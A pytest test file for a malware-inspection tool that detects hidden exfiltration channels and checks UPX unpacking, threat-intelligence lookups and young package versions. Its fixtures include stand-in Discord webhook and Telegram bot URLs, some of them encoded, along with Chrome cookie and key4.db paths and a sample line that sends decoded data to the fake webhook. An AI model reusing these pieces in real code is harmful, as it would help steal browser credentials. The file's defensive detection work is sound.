"""Where what is stolen would go. Every address here is invented, and none is ever contacted."""

import base64
import json
import zlib
from datetime import UTC, datetime, timedelta

import pytest

from route import exits, files, locks, projects, registries, traces
from route.case import PROOF, Case
from route.tools import Tool
from whatwillrun.reputation import BAZAAR, MalwareBazaar

HOOK = "https://discord.com/api/webhooks/123456789012345678/AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
BOT = "https://api.telegram.org/bot1234567890:AAabcdefghijklmnopqrstuvwxyzABCDEFG/sendDocument"
COOKIES = r"C:\Users\x\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies"


def coded(text):
    return base64.b64encode(text.encode()).decode()


@pytest.mark.parametrize(("line", "kind", "hidden"), [
    (HOOK, "discord", ""), (BOT, "telegram", ""), (f"x = b64decode('{coded(HOOK)}')", "discord", "base64"), (f"'{coded(coded(BOT))}'", "telegram", "base64"),
    (HOOK.encode().hex(), "discord", "hex"), (HOOK[::-1], "discord", "backwards"),
    (base64.b64encode(HOOK.encode("utf-16-le")).decode(), "discord", "base64"), (base64.b64encode(zlib.compress(HOOK.encode() * 3)).decode(), "discord", "base64"),
    ("token = '1234567890:AAabcdefghijklmnopqrstuvwxyzABCDEFG'", "telegram", ""),
])  # fmt: skip
def test_a_way_out_is_found_even_when_it_is_hidden(line, kind, hidden):
    found = exits.find(["import os", line])
    assert (found[0].kind, found[0].hidden) == (kind, hidden)
    assert all(
        "AbCdEf" not in one.where and "AAabc" not in one.where for one in found
    )  # its secret part is not told


@pytest.mark.parametrize("line", [
    "see https://discord.com/channels/1/2 and https://discord.gg/abc", "https://telegram.org/faq", "version 1.2.3.4", "http://127.0.0.1:8080/", "http://192.168.1.20/a",
    "smtp.gmail.com", "https://steamcommunity.com/profiles/76561197960287930", "http://93.184.216.34/file", "A" * 5_000, coded("just a sentence that is long enough to be read"),
])  # fmt: skip
def test_an_ordinary_address_is_no_way_out(line):
    assert exits.find([line]) == []


def test_some_places_only_count_beside_secrets():
    lines = [
        "smtp.gmail.com",
        "https://steamcommunity.com/profiles/76561197960287930",
        "http://93.184.216.34:13441/",
    ]
    assert [one.kind for one in exits.find(lines, secrets=True)] == ["relay", "mail", "server"]


def test_the_secret_part_never_reaches_the_report():
    for line in (HOOK, BOT):
        shown = traces.look([line])[0].text
        assert "AbCdEf" not in shown and "AAabc" not in shown and "…" in shown
    assert traces.mask("nothing here 12:30") == "nothing here 12:30"


def route(tmp_path, monkeypatch, name, text):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path / "home"))
    for variable in ("VT_API_KEY", "VIRUSTOTAL_API_KEY", "ABUSECH_AUTH_KEY"):
        monkeypatch.setenv(variable, "")
    case = Case.open(name, "file", name, "en")
    path = tmp_path / name
    path.write_text(text, "utf-8")
    made = files.FileRoute(case)
    made.items = [files.unpack.describe(1, path, name)]
    made._plan_traces()
    made._do(case.step("traces"), made._traces)
    made._do(case.step("exits"), made._exits)
    return made, case


def test_secrets_and_a_hidden_channel_are_a_stealer(tmp_path, monkeypatch):
    _made, case = route(
        tmp_path, monkeypatch, "a.py", f"p = r'{COOKIES}'\nk = 'key4.db'\nsend(b64decode('{coded(HOOK)}'))\n"
    )
    assert "Discord" in case.step("exits").result and "base64" in case.step("exits").result
    assert any(one.weight == PROOF and one.family == "secrets" for one in case.findings)
    assert any("Discord channel" in one["text"] for one in case.happens)


def test_nothing_is_said_of_an_ordinary_script(tmp_path, monkeypatch):
    _, case = route(tmp_path, monkeypatch, "a.py", "print('hello')\n")
    assert case.step("exits").result.startswith("no channel") and not case.findings


def test_what_a_known_malware_takes_is_told(tmp_path, monkeypatch):
    made, case = route(tmp_path, monkeypatch, "a.py", "print('hello')\n")
    case.find(PROOF, "yara", "SIGNATURE_BASE_Lumma_Stealer: detects it")
    made._known_malware()
    row = case.happens[-1]
    assert (
        "Lumma Stealer" in row["text"]
        and "passwords saved in the browsers" in row["text"]
        and "attack.mitre.org" in row["how"]
    )


def test_the_servers_that_a_sandbox_read_in_the_malware():
    from web import FakeWeb

    told = {"query_status": "ok", "data": [{"sha256_hash": "a" * 64, "signature": "RedLineStealer", "vendor_intel": {
        "Triage": {"malware_config": [{"extraction": "c2", "family": "redline", "c2": "93.184.216.34:13441"}, "odd"]}}}]}  # fmt: skip
    assert MalwareBazaar(FakeWeb({f"{BAZAAR}?query=get_info&hash={'a' * 64}": told}), "k").look_up(
        "a" * 64
    ).servers == (("93.184.216.34:13441", "redline"),)
    told["data"][0]["vendor_intel"] = {"Triage": {"malware_config": None}}
    assert (
        MalwareBazaar(FakeWeb({f"{BAZAAR}?query=get_info&hash={'a' * 64}": told}), "k")
        .look_up("a" * 64)
        .servers
        == ()
    )


def test_threatfox_names_the_server(site):
    row = {
        "id": "1",
        "ioc": "93.184.216.34:13441",
        "threat_type": "botnet_cc",
        "malware_printable": "RedLine Stealer",
        "confidence_level": 100,
    }
    server = site({"/api/v1/": json.dumps({"query_status": "ok", "data": [row, {"threat_type": "other"}]})})
    found = exits.threatfox("k", "a" * 64, (), server.url.rstrip("/") + "/api/v1/")
    assert [(one.where, one.malware) for one in found] == [("93.184.216.34:13441", "RedLine Stealer")]
    assert exits.threatfox("k", "a" * 64, (), "http://127.0.0.1:9/") is None


# UPX: its own program undoes it


def test_the_mark_of_upx():
    assert locks.squeezed(b"MZ" + bytes(500) + b"UPX0") and locks.squeezed(b"\x7fELF", b"UPX!" + bytes(30))
    assert not locks.squeezed(b"MZ" + bytes(6_000) + b"UPX!")


@pytest.mark.parametrize(
    ("code", "written", "answer"), [(0, b"MZ the program", "UPX"), (1, None, "changed"), (2, b"MZ", "UPX")]
)
def test_what_upx_answers(tmp_path, monkeypatch, code, written, answer):
    asked = []

    def run(command, seconds, **more):
        asked.append(command)
        if written:
            (tmp_path / "out").write_bytes(written)
        return type("Ran", (), {"code": code, "late": False})()

    monkeypatch.setattr(locks, "run", run)
    told = locks.upx("C:/upx.exe", tmp_path / "-odd.exe", tmp_path / "out", 1_000)
    assert (told if isinstance(told, str) else told.by) == answer
    assert asked[0][-2] == "--" and "-d" in asked[0] and not (tmp_path / "out").exists()
    if written:
        assert told.whole and told.data == written


def test_a_program_that_upx_refuses_is_said(tmp_path, monkeypatch):
    made, case = route(tmp_path, monkeypatch, "a.py", "x")
    monkeypatch.setattr(Tool, "path", lambda self: tmp_path / "upx.exe")
    monkeypatch.setattr(locks, "upx", lambda *told: "changed")
    opened, why = made._unsqueeze(made.items[0], tmp_path / "f")
    assert (
        opened is None
        and "changed" in why
        and any("can no longer open it" in one.text for one in case.findings)
    )


# A version that has just come out


def days_ago(count):
    return (datetime.now(UTC) - timedelta(days=count)).strftime("%Y-%m-%dT%H:%M:%SZ")


def test_the_last_version_that_people_had_time_to_examine():
    dates = {
        "1.0.0": days_ago(400),
        "1.1.0": days_ago(30),
        "2.0.0-beta.1": days_ago(20),
        "1.2.0": days_ago(2),
    }
    assert registries.rested(dates, "1.2.0") == ("1.1.0", days_ago(30)[:10])
    assert registries.rested(dates, "1.1.0") == ("", "")
    assert registries.rested({"1.2.0": days_ago(2)}, "1.2.0") == ("", "")
    assert registries.rested({}, "1.2.0") == ("", "")


@pytest.mark.parametrize(("age", "rested", "holes", "words"), [
    (2, ("1.1.0", "2026-01-02"), 0, "or take version 1.1.0"), (2, ("1.1.0", "2026-01-02"), 3, "3 known holes"), (2, ("", ""), 0, "no older one"), (30, ("", ""), 0, "out for 30 days"),
])  # fmt: skip
def test_a_young_version_gives_an_advice_and_no_accusation(tmp_path, monkeypatch, age, rested, holes, words):
    monkeypatch.setenv("WHATWILLRUN_HOME", str(tmp_path))
    case = Case.open("thing", "package", "thing", "en")
    made = projects.ProjectRoute(case)
    made.got = registries.Got(
        name="thing", version="1.2.0", updated=days_ago(age)[:10], rested=rested, ecosystem="npm"
    )
    monkeypatch.setattr(registries, "post", lambda address, question: ({"vulns": [{}] * holes}, ""))
    step = case.plan("fresh", "origin", "?", "Its date")
    made._do(step, made._fresh)
    assert words in step.result and ("wait until" in step.result) == (age < 7)
    assert all(one.weight == "note" for one in case.findings) and len(case.findings) == (age < 7)
